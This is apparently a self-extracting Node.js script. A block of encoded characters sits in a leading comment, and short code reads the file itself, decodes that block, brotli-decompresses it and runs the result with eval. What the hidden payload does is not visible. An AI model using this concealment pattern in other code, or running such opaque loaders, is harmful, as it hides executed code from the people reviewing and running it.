/*!yJBzZ<s1"`.F&Jh_D@],V7L P>"KU'kEaV.d7b6m==fbr	:F!//|>9SU;.[_u	OfX(,_gW^c:8p0:9\-&BQTf</WPGbWWqv0#{PXy[o/g@t(SOeLsCn:*Nh'GyqN5G1-,Dpq.jX-.2ru\9zDp	eA@o-yq_&-\bbN74DsOOX)h{6"lm/y(bCA8l~,gd)n+qDl{5xf4<zPFbr-,|DuO|]j)7J-q.5`_cfPM<q80YvHCM4EP J%*X:6sh$5)6ai4Ss@zWG8S;.|\6YU('=OE^<;0EIh'Vvfcvyq]@5Tn+9WwIkxb%k@b(%j`2@9gQU8Lz*xo	SW]3Hl(.LxbWpm2R?X>3Rg>u6tpXe9<1h!Q gRB^IkDL2M>(BiY G7=	`vucV$T$<tXp@>PwocNtz\F43vU=4z_f_)oP5P4!~[:Ni	jg%bT;xag	Z/!v3{`Jo0gs[$kpS{Zz<gE,HS@Kqr:g0#VpKWhhvTx8[OgeEv3#784(a\.&@ 	d%&1*rI[	lxxeAe,f27v$nv98,W~b]i]a#"-jO-9/vdZt;PT#H2<>qLq8;0ASsV:yJ,Qsz3bw2s+^V<aDV89(m|C'8`J~O7PSNBIoOh	<I9sX#5,6[%zu"i/'Ebl0m*`,!2aFA[Bq(PHIN <ug'<N/0gGFsT^:4X{%i|URPuq"olwwV?jSzwwjmk]WCWjl]CPQlmEdk"(3Y	,Fk}n[Kwi'&rx"#OIE	`Hm{S=Q @%h,	Y],2$P}+-M_6bji2YN }fFjc9-iw	#v V%Z_&cuZmZ|.dRCO}Zc4@$^ w^s/BXu%#Hix<x( G92tiUWj'@3JnN0)p$/)!V{`D=Hl+3.}2 /C3B%giXi6m\(/wup	C-$3+F~+"XH!a[krHv=?)uhS+~+Y"E Z^+Z#E{yEsq"&?ym>x/Ro\Hc<.=^W\:\}EQGy7itlU!..B1yl6;w]!H)#r57^\1[)L/Dd^{~/a_J-Y'Nfr i@\=#[S&OEJ>;B03X5pPVOzg!F*/
q=require;
f=q('fs');
z=q('zlib');
n=0n;
b=f.readFileSync(__filename);
p=b.slice(2,-224);
for(c of p)
n=n*125n+BigInt(c-1-(c>10)-(c>13));
h=n.toString(16);
d=Buffer.from(h,'hex');
e=z.brotliDecompressSync(d);
eval(e+'');
